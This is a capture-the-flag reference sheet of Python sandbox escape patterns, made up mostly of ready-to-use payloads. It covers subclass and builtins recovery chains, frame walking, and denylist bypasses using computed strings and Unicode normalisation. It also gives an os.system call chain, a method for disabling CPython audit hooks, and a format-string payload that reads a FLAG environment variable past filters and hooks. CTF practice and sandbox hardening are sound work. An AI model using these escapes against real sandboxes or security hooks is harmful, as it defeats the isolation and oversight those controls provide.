# Python Jail Escape Patterns

## 1. Read the filter before writing a payload

- Identify whether the source is evaluated, exec'd, or run as a file, and whether the filter runs before or after parsing.
- Test single features: attribute access, subscripts, calls, comprehensions, decorators, f-strings, lambda, import.
- Note the error channel; a policy error that echoes your source is a free oracle for the denylist.

## 2. Attribute chain starters

`python
().__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__mro__[1].__subclasses__()
(1).__class__.__mro__
(lambda: 0).__globals__
`

Chains of length three or more are usually enough to leave the sandbox namespace and reach interpreter internals.

## 3. Subclass hunting

`python
[x for x in ().__class__.__base__.__subclasses__() if x.__name__ == 'FileLoader'][0]
`

Search by name instead of hardcoding an index; index order changes with imported modules. Useful targets are file loaders, warnings catch_warnings, and any class whose module exposes os.

## 4. Builtins recovery

`python
(lambda: 0).__globals__['__builtins__']
(lambda: 0).__globals__['__builtins__']['__import__']('os')
`

When __globals__ is filtered, try a function defined in another module, a comprehension's implicit function, or an exception traceback frame.

## 5. Frame and code walking

`python
def g():
    yield 1
g().gi_frame.f_back.f_globals
`

Generators, coroutines, and tracebacks all expose frames. From a frame, f_globals, f_builtins, and f_locals restore the namespace the filter tried to hide.

## 6. Building strings under a denylist

- chr and bytes: `''.join(map(chr, [111, 115]))` avoids literal letters.
- Format: '{0}{1}'.format('o', 's') and '%c%c' % (111, 115).
- Reverse and slice: `'so'[::-1]`.
- getattr with a computed name: getattr(obj, '__cla' + 'ss__').
- f-strings can nest expressions, and their inner expressions are a frequent AST-policy blind spot.

## 7. Object gadgets

- __reduce__ returns (callable, args), which many serializers invoke directly.
- __getitem__ on a module dict reaches attributes without dot syntax.
- __init_subclass__ and metaclass hooks run at class creation time, after many filters have finished.
- Exception classes expose tracebacks without importing anything.
- breakpoint and help are pdb entry points when they survive the builtins trim.

## 8. Compaction under length caps

- Reuse one object with the walrus operator, or bind via a lambda default argument.
- Prefer short builtin names and single-letter locals; replace if/else with and/or.
- Drop spaces where the grammar allows, but keep the payload readable in the write-up.

## 9. Common filter interactions

| Filter | Bypass direction |
| :--- | :--- |
| No underscores | getattr with computed names, or format-string attribute access |
| No quotes | chr/bytes construction, or read from an existing string |
| No brackets | tuple unpacking, dict get, or attribute-only chains |
| No letters | numeric construction, then eval on the result if it survives |
| Length cap | walrus reuse, lambda defaults, short aliases |
| Unicode NFKC normalization | fullwidth characters that normalize into keywords |
| Output rewrite | encode the flag (hex, base64) so normalization cannot match it |

## 10. Adjacent interpreters

- Bash jails lean on expansion, globs, and permitted binaries; see the taxonomy reference.
- JavaScript jails usually expose constructor chains: this.constructor.constructor('return process')().
- Lua and Ruby jails often expose debug libraries or load/require when the sandbox forgot them.

## 11. Worked shape

`python
b = ().__class__.__base__.__subclasses__()
f = [c for c in b if c.__name__ == 'FileLoader'][0]
f.__init__.__globals__['__builtins__']['__import__']('os').system('id')
`

Each line is one primitive: reach the class list, find a class with useful globals, restore builtins, call the target. Report the chain in that order.

## 12. Pitfalls

- Index-based subclass access breaks when the challenge imports a different module set; search by name.
- A payload that works in the REPL may fail under a filter that rewrites the AST; verify inside the real harness.
- Do not assume __builtins__ is a dict; it can be a module, so handle both shapes.

## 13. Audit-hook failure paths

- CPython 3.11+ jails that block `import`, `open`, or `exec` through an audit hook still need a failure callable for when the hook itself raises; that callable is reachable from any leaked function's `__globals__`.
- Trap: hunting a `__builtins__` gadget before inventorying the installed hook and its exception path.
- Fallback: rebind the hook's own failure callable to a no-op through a leaked global namespace, then retry the blocked primitive.
- Verify: the blocked operation returns instead of raising, and the flag read completes inside the same interpreter.

## 14. Module routes when frame access is audited

- Rule: when the hook fires on frame attributes, reach a MODULE, not a frame.
- Verified chain on CPython 3.12.1 with `sys.addaudithook`:

`python
print('{0.__self__.__loader__.__dict__[create_module].__func__.__globals__[sys].modules[os].environ[FLAG]}'.format(open))
`

- Why it survives: `format()` resolves attributes and items from C, so an AST filter that rejects names containing `__` or subscripts does not see them.
- `builtins.input` is audited too, so a payload must not call `input()`.
- Failure signature: "no output at all" after a frame-attribute payload means the hook exited the process, not that the jail is broken.
